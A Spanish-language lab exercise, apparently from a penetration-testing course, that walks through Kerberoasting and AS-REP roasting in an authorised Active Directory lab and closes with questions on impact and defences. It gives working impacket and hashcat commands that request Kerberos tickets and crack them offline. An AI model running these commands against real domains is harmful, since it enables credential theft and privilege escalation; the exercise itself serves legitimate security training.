# 🏋️ Ejercicio 01: Kerberoasting y AS-REP roasting

**Tiempo:** 60 min · **Blanco:** laboratorio AD autorizado

> ⚖️ Solo laboratorios AD autorizados.

---

## 🎯 Objetivo

Ejecutar los dos ataques de roasting y crackear los hashes.

## Paso 1: Kerberoasting

```bash
impacket-GetUserSPNs -request -dc-ip DC_IP empresa.local/usuario:clave -outputfile kerb.txt
```

**Responde:**
- ¿Qué cuentas de servicio obtuviste? ¿Alguna parece privilegiada?

## Paso 2: Crackear el TGS

```bash
hashcat -m 13100 -a 0 kerb.txt /usr/share/wordlists/rockyou.txt
```

**Responde:**
- ¿Cayó alguna contraseña? ¿Era débil?

## Paso 3: AS-REP roasting

```bash
impacket-GetNPUsers -dc-ip DC_IP empresa.local/ -usersfile usuarios.txt -no-pass -outputfile asrep.txt
hashcat -m 18200 -a 0 asrep.txt rockyou.txt
```

**Responde:**
- ¿Había cuentas sin preautenticación? ¿Crackeaste alguna?

## Paso 4: Impacto

**Responde:**
- Con las credenciales obtenidas, ¿qué podrías hacer ahora? ¿Son de Domain Admin?

## Paso 5: Defensa

**Responde:**
- ¿Qué defensa concreta haría inútil cada ataque?

---

## ✅ Al terminar

- [ ] Ejecuté Kerberoasting y crackeé un TGS
- [ ] Ejecuté AS-REP roasting
- [ ] Entiendo las defensas

[← Teoría](../1-teoria/04-defensa-reporte.md) · [Siguiente: Movimiento lateral →](02-movimiento-lateral.md)